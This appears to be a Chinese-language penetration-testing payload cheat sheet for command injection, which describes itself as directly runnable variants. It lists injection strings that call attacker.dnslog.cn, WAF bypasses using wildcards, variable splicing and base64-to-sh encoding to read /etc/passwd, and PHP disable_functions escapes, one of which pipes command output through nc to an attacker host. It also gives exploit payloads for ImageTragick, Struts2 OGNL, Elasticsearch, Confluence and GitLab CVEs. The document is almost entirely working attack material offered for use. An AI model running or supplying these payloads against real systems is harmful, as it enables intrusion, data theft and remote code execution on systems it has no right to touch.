# payload 原文 · command-injection

> 来源：DJ 原包 command-injection.md，代码块原样搬入（19 块 / 69 行）。
> 用法：`payload形态库.md` 讲形态分类；本文件给**可直接跑的具体变体**。不要通读，按需 grep。


## 2.2 首轮 payload 集

```bash
;id
|id
||id
&&id
`id`
$(id)
%0aid
%0d%0aid
;ping -c 3 attacker.dnslog.cn
|ping -c 3 attacker.dnslog.cn
```


## 3.2 通配符绕过（最常用 — WAF 不识别）

```bash
cat /etc/passwd → /???/??t /???/???sw?
whoami → /???/???am?
nc → /???/?c
bash → /???/??sh
```

```bash
; /???/??t /???/???sw?       # cat /etc/passwd
; /???/???am?                 # whoami
```


## 3.3 变量拼接绕过

```bash
a=who;b=ami;$a$b              # whoami
a=c;b=at;$a$b /etc/passwd     # cat /etc/passwd
```


## 3.5 编码绕过

```bash
# Base64
echo aWQ=|base64 -d|sh        # id

# Hex
echo 6964|xxd -r -p|sh        # id

# Octal
echo $'\151\144'|sh            # id

# XOR
echo "XOR'd_payload"|sh
```


## 3.6 路径绕过

```bash
/bin/cat /etc/passwd → /???/?at /???/???sw?
/etc/passwd → /???/???sw?
/usr/bin/id → /???/???/??/id
```


## 3.7 关键字嵌套

```bash
whowhoamiami          # 删除内层 whoami 后剩余 whoami
ccatat                # 删除内层 cat 后剩余 cat
pippi pipng           # 删除内层 pi 后剩余 ping
```


## 4.2 FFI（PHP ≥ 7.4）

```php
$ffi = FFI::cdef("int system(const char *command);", "libc.so.6");
$ffi->system("id");
```


## 4.3 Mail function（PHP < 7.4）

```php
# 通过第 5 参数注入 -X 写文件
mail("a@b.com", "", "", "", "-X /var/www/html/shell.php");
# 配合写文件内容到邮件 body
```


## 4.4 imap_open（CVE-2018-19518）

```php
$server = "x -oProxyCommand=echo\t" . base64_encode("id|nc attacker 4444") . "|base64\t-d|sh}";
imap_open("{" . $server . ":143/imap}INBOX", "", "");
```


## 4.5 putenv + error_log

```php
putenv("LD_PRELOAD=evil.so");
error_log("test", 1, "a@b.com");
# evil.so 的构造函数中执行命令
```


## 4.6 Windows COM（Windows only）

```php
$com = new COM('WScript.shell');
$exec = $com->exec('cmd /c whoami');
```


## 5.1 ImageMagick（ImageTragick）

```text
push graphic-context
viewing 1 1 1 1
fill 'url(https://example.com/image.jpg"|ls "-la)'
pop graphic-context
```

```bash
# 注入 metadata 触发文件读取
magick identify -verbose evil.png
```


## 5.2 FFmpeg

```bash
# concat 协议
ffmpeg -i "concat:http://attacker/evil.m3u8" -c copy out.mp4
# m3u8 内含 SSRF / 文件读取
```


## 5.3 Elasticsearch

```bash
# Groovy 脚本（CVE-2015-1427）
POST /_search?pretty
{"script_fields":{"exec":{"script":"java.lang.Runtime.getRuntime().exec('id')"}}}

# Spring SpEL（CVE-2014-6271）
POST /_search
{"script_fields":{"exec":{"script":"java.lang.Runtime.getRuntime().exec(\"id\")"}}}
```


## 5.4 Struts2

```text
Content-Type: %{(#_='multipart/form-data').(#_memberAccess=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).(#cmd='id').(#iswin=(@java.lang.System@getProperty('os.name').toLowerCase().contains('win'))).(#cmds=(#iswin?{'cmd','/c',#cmd}:{'/bin/bash','-c',#cmd})).(#p=new java.lang.ProcessBuilder(#cmds)).(#p.redirectErrorStream(true)).(#process=#p.start())}
```


## 5.6 Confluence（CVE-2022-26134）

```bash
# OGNL 注入
curl "https://target/${(@java.lang.Runtime@getRuntime().exec('id'))}/"
```


## 5.7 GitLab（CVE-2021-22205）

```bash
# ExifTool 任意代码执行
djvumake exploit.djvu INFO=0,10 BGjp=/dev/null Sjbz=#Sjbz1 ANTA=#ANTA1
# 上传到 GitLab 触发 ExifTool 解析
```
